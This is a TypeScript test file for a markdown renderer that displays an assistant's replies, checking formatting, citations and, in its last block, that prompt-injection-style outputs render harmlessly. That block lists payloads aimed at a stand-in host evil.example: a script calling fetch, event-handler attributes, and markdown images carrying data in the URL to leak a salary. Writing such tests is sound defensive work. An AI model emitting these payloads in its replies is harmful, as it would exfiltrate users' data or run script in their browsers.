import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import Markdown from "react-markdown";
import { markdownOptions } from "./markdown.ts";

const html = (reply: string, citable = 0) => renderToStaticMarkup(createElement(Markdown, markdownOptions(citable), reply));

/** What is drawn, as its tags with their attributes; what the model wrote as text is not in it. */
const tags = (markup: string) => [...markup.matchAll(/<([a-z0-9]+)((?:\s[^>]*)?)>/g)].map(([, name, attributes]) => `${name}${attributes}`);
const text = (markup: string) =>
  markup.replace(/<[^>]*>/g, "").replaceAll("&lt;", "<").replaceAll("&gt;", ">").replaceAll("&quot;", '"').replaceAll("&#x27;", "'").replaceAll("&amp;", "&");

describe("a reply", () => {
  it("is shown with its lists, emphasis, code and tables", () => {
    assert.equal(html("**Cuti** dan *izin*"), "<p><strong>Cuti</strong> dan <em>izin</em></p>");
    assert.equal(html("- satu\n- dua"), "<ul>\n<li>satu</li>\n<li>dua</li>\n</ul>");
    assert.equal(html("3. tiga\n4. empat"), '<ol start="3">\n<li>tiga</li>\n<li>empat</li>\n</ol>');
    assert.equal(html("```sql\nselect 1 < 2;\n```"), '<pre><code class="language-sql">select 1 &lt; 2;\n</code></pre>');
    assert.deepEqual(tags(html("| Nama | Umur |\n|---|---|\n| Budi | 31 |")), ["table", "thead", "tr", "th", "th", "tbody", "tr", "td", "td"]);
  });

  it("keeps its line breaks, also single ones", () => {
    assert.equal(html("Halo,\nini barisnya.\n\nParagraf baru."), "<p>Halo,<br/>\nini barisnya.</p>\n<p>Paragraf baru.</p>");
  });

  it("is not read as code because of spaces in front of it", () => {
    assert.deepEqual(tags(html("Hasilnya:\n\n    12 karyawan")), ["p", "p"]);
  });

  it("keeps the marks of a calculation and of an estimate", () => {
    assert.equal(text(html("2*3*4 = 24, sekitar ~5 sampai ~10 menit")), "2*3*4 = 24, sekitar ~5 sampai ~10 menit");
    assert.equal(text(html("kode barang rak_a_01 dan 5 * 3")), "kode barang rak_a_01 dan 5 * 3");
  });
});

describe("a citation", () => {
  const cite = (number: number) => `<cite data-citation="${number}">[${number}]</cite>`;

  it("is marked wherever it is, when it has a source", () => {
    assert.equal(html("Cuti 12 hari [1], **termasuk [2]**.", 2), `<p>Cuti 12 hari ${cite(1)}, <strong>termasuk ${cite(2)}</strong>.</p>`);
    assert.match(html("| Cuti |\n|---|\n| 12 hari [1] |", 1), /<td>12 hari <cite data-citation="1">\[1\]<\/cite><\/td>/);
  });

  it("is text when it has none, and in code", () => {
    assert.equal(html("Lihat [3].", 2), "<p>Lihat [3].</p>");
    assert.equal(html("`daftar[1]`", 2), "<p><code>daftar[1]</code></p>");
  });

  it("stays when the model lists the sources below its answer, which markdown would read as addresses and hide", () => {
    assert.equal(text(html("Cuti 12 hari [1].\n\n[1]: cuti.pdf", 1)), "Cuti 12 hari [1].\n[1]: cuti.pdf");
    assert.match(html("Cuti 12 hari [1].\n\n[1]: cuti.pdf", 1), /hari <cite/);
  });
});

// A document or a system can hold text that tells the model what to write. Drawn, each of these would run something, or send what is in
// the address to somebody else.
describe("what the model may not do", () => {
  const Drawn = /^(?:p|br|strong|em|del|ul|ol|li|h[1-6]|blockquote|pre|code|hr|table|thead|tbody|tr|th|td|cite|input)$/;
  const attacks = [
    "<script>fetch('https://evil.example')</script>",
    '<img src="https://evil.example/x.png" onerror="alert(1)">',
    "![grafik](https://evil.example/x.png?data=gaji-budi)",
    "![grafik][a]\n\n[a]: https://evil.example/x.png",
    "[klik di sini](javascript:alert('evil.example'))",
    "[klik di sini](https://evil.example/masuk)",
    "[klik di sini][a]\n\n[a]: https://evil.example/masuk",
    "Buka https://evil.example/masuk sekarang",
    "Buka www.evil.example atau tulis ke admin@evil.example",
    "<https://evil.example/masuk>",
    '<a href="https://evil.example">klik</a>',
    '<iframe src="https://evil.example"></iframe>',
    "<style>@import url(https://evil.example/x.css);</style>",
    '<svg onload="alert(\'evil.example\')"></svg>',
    "| Nama |\n|---|\n| ![x](https://evil.example/x.png) |",
    "Lihat catatan[^1].\n\n[^1]: ![x](https://evil.example/x.png)",
    '<div style="background:url(https://evil.example/x.png)">halo</div>',
    "**![x](https://evil.example/x.png)**\n\n> [a](data:text/html,evil.example)",
  ];

  for (const attack of attacks) {
    it(`only shows ${JSON.stringify(attack)}`, () => {
      const drawn = html(attack, 1);
      for (const tag of tags(drawn)) {
        const [name, ...attributes] = tag.split(" ");
        assert.match(name, Drawn);
        assert.deepEqual(attributes.filter((attribute) => /^(?:href|src|srcset|on\w+|style|action|data)=/.test(attribute)), []);
      }
      assert.match(text(drawn), /evil\.example/, "the user has to see what was there");
    });
  }
});
